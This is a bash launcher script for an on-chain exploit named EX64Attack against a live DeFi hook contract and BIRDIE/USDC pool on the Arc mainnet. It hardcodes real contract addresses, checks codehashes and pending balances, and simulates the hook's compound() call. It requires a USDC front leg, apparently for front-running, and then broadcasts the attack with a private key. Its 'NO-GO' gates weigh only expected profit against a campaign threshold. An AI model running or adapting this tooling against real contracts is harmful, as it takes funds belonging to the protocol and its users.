#!/usr/bin/env bash
# EX-64 guarded launcher: preflight + dry-run default + chain-id check + NO-GO gates.
# VERDICT NO-GO: live BIRDIE pending yields max ~1.27 USDC gross (~1.09 net from ETH
# treasury after gas/bridge/swap), below the $5 campaign threshold and one-shot.
set -euo pipefail
cd "$(dirname "$0")"

MODE="${1:---dry-run}"
if [[ "$MODE" != "--dry-run" && "$MODE" != "--broadcast" ]]; then
  echo "Usage: $0 [--dry-run|--broadcast]" >&2
  exit 2
fi

RPC_URL="${RPC_URL:?set RPC_URL to an Arc mainnet RPC (chain id 5042)}"
HOOK="0xca55CDde6578F6f8113dd339520E13418Abc2acC"
FACTORY="0x1ca37B3C40e89aaD48b5ad3352269c2293CFD3DA"
BIRDIE="0x5EEAc08de1E49a049281DA67Eae4b90AeB9D0087"
USDC="0x3600000000000000000000000000000000000000"
PM="0x8366a39CC670B4001A1121B8F6A443A643e40951"
POOLID="0xe27e6335685d6751b6b1819b66b35032e9ae58599136c4bbaa5a226ab16e662b"
EXPECTED_HOOK_HASH="0x4ab6ea2220eabb882838be7c877e0e9cf53791295c43f68e5c24c8e96fac7ac7"
EXPECTED_FACTORY_HASH="0xea66f55fcf33d914e8512a7743b55d37157bf5c90fae6df9b4c18e3890fbddf6"
EXPECTED_PL=56958626
EXPECTED_PH=56958626
EXPECTED_HOOK_USDC=385075048
PINNED_BLOCK=37616682

chain_id=$(cast chain-id --rpc-url "$RPC_URL")
if [[ "$chain_id" != "5042" ]]; then
  echo "ABORT: chain id=$chain_id expected 5042 (Arc)" >&2
  exit 1
fi
block=$(cast block-number --rpc-url "$RPC_URL")
hook_hash=$(cast keccak "$(cast code "$HOOK" --rpc-url "$RPC_URL")")
factory_hash=$(cast keccak "$(cast code "$FACTORY" --rpc-url "$RPC_URL")")
if [[ "$hook_hash" != "$EXPECTED_HOOK_HASH" || "$factory_hash" != "$EXPECTED_FACTORY_HASH" ]]; then
  echo "ABORT: codehash mismatch hook=$hook_hash factory=$factory_hash" >&2
  exit 1
fi
pending=$(cast call "$HOOK" "pendingOf(bytes32)(uint128,uint128)" "$POOLID" --rpc-url "$RPC_URL")
pl=$(echo "$pending" | sed -n '1p' | awk '{print $1}')
ph=$(echo "$pending" | sed -n '2p' | awk '{print $1}')
hook_bal=$(cast call "$USDC" "balanceOf(address)(uint256)" "$HOOK" --rpc-url "$RPC_URL" | awk '{print $1}')
pm_bal=$(cast call "$USDC" "balanceOf(address)(uint256)" "$PM" --rpc-url "$RPC_URL" | awk '{print $1}')
slot0=$(cast call 0xF3334192D15450CdD385c8B70e03f9A6bD9E673b "getSlot0(bytes32)(uint160,int24,uint24,uint24)" "$POOLID" --rpc-url "$RPC_URL")
tick=$(echo "$slot0" | sed -n '2p' | awk '{print $1}')
liq=$(cast call 0xF3334192D15450CdD385c8B70e03f9A6bD9E673b "getLiquidity(bytes32)(uint128)" "$POOLID" --rpc-url "$RPC_URL" | awk '{print $1}')

if [[ "$pl" != "$EXPECTED_PL" || "$ph" != "$EXPECTED_PH" ]]; then
  echo "ABORT: BIRDIE pending changed (low=$pl high=$ph vs pinned $EXPECTED_PL/$EXPECTED_PH); re-optimize before broadcasting." >&2
  exit 1
fi
if (( hook_bal < EXPECTED_HOOK_USDC )); then
  echo "ABORT: hook USDC balance $hook_bal < $EXPECTED_HOOK_USDC" >&2
  exit 1
fi

ELIGIBLE=0
if comp_out=$(cast call "$HOOK" "compound((address,address,uint24,int24,address),uint256,uint256,uint256)" "($USDC,$BIRDIE,0,200,$HOOK)" 37200000000000000 28239000000000000000000000 1000000000000 --from 0x000000000000000000000000000000000000dEaD --rpc-url "$RPC_URL" 2>&1); then
  ELIGIBLE=1
  GATE="compound eth_call SUCCEEDS; cooldown inactive and pending sufficient"
else
  GATE="compound eth_call REVERTS: $(echo "$comp_out" | head -1)"
fi

echo "EX-64 preflight"
echo "  chain_id=5042 latest_block=$block pinned_check_block=$PINNED_BLOCK"
echo "  hook=$HOOK hash=$hook_hash factory_hash=$factory_hash"
echo "  BIRDIE_pool=$POOLID tick=$tick liquidity=$liq"
echo "  pending_low=$pl pending_high=$ph hook_usdc=$hook_bal pm_usdc=$pm_bal"
echo "  gate: $GATE"
echo "  NO-GO: max gross ~1.273 USDC, net from ETH treasury ~1.09 USD (<5 USD), one-shot (cooldown 240 blocks, pending drained)."

if [[ "$MODE" == "--dry-run" ]]; then
  echo "  mode=DRY_RUN (no broadcast). Running pinned live-state fork test (MockUSDC model for 0x3600)..."
  forge test --fork-url "$RPC_URL" --fork-block-number "$PINNED_BLOCK" -vv
  echo "DRY-RUN complete. No transaction broadcast. Do not broadcast a sub-5 one-shot NO-GO without explicit override."
  exit 0
fi

: "${PRIVATE_KEY:?set PRIVATE_KEY for --broadcast}"
if [[ "${CONFIRM_BROADCAST:-}" != "YES_I_UNDERSTAND_EX64" ]]; then
  echo "ABORT: set CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX64" >&2
  exit 1
fi
if [[ "${ACKNOWLEDGE_NO_GO:-}" != "YES_I_UNDERSTAND_SUB5_USD_ONE_SHOT" ]]; then
  echo "ABORT: NO-GO package. Set ACKNOWLEDGE_NO_GO=YES_I_UNDERSTAND_SUB5_USD_ONE_SHOT only if you accept expected net below 5 USD and one-shot cooldown." >&2
  exit 1
fi
if [[ "$ELIGIBLE" != "1" ]]; then
  echo "ABORT: compound is not currently eligible (cooldown or pending/state changed)." >&2
  exit 1
fi

sender=$(cast wallet address --private-key "$PRIVATE_KEY")
sender_usdc=$(cast call "$USDC" "balanceOf(address)(uint256)" "$sender" --rpc-url "$RPC_URL" | awk '{print $1}')
front="${FRONT_QUOTE_IN:-100000000}"
if (( sender_usdc < front + 1000000 )); then
  echo "ABORT: sender $sender USDC balance $sender_usdc < required front leg $front + gas buffer 1 USDC" >&2
  exit 1
fi
BROADCAST_RPC_URL="${BROADCAST_RPC_URL:-$RPC_URL}"
bchain=$(cast chain-id --rpc-url "$BROADCAST_RPC_URL")
if [[ "$bchain" != "5042" ]]; then
  echo "ABORT: BROADCAST_RPC_URL chain id=$bchain expected 5042" >&2
  exit 1
fi
echo "  sender=$sender usdc_balance=$sender_usdc"
echo "  broadcast via $BROADCAST_RPC_URL (Arc permissioned sequencer; no public mempool gossip; priority-fee ordering)"
if [[ "${SKIP_SIMULATION:-0}" == "1" ]]; then
  DRY_RUN=0 forge script script/EX64Attack.s.sol:EX64Attack --rpc-url "$BROADCAST_RPC_URL" --broadcast --skip-simulation -vvvv
else
  DRY_RUN=0 forge script script/EX64Attack.s.sol:EX64Attack --rpc-url "$BROADCAST_RPC_URL" --broadcast -vvvv
fi
echo "BROADCAST complete; verify USDC balance delta and pending spent on explorer.arc.io."
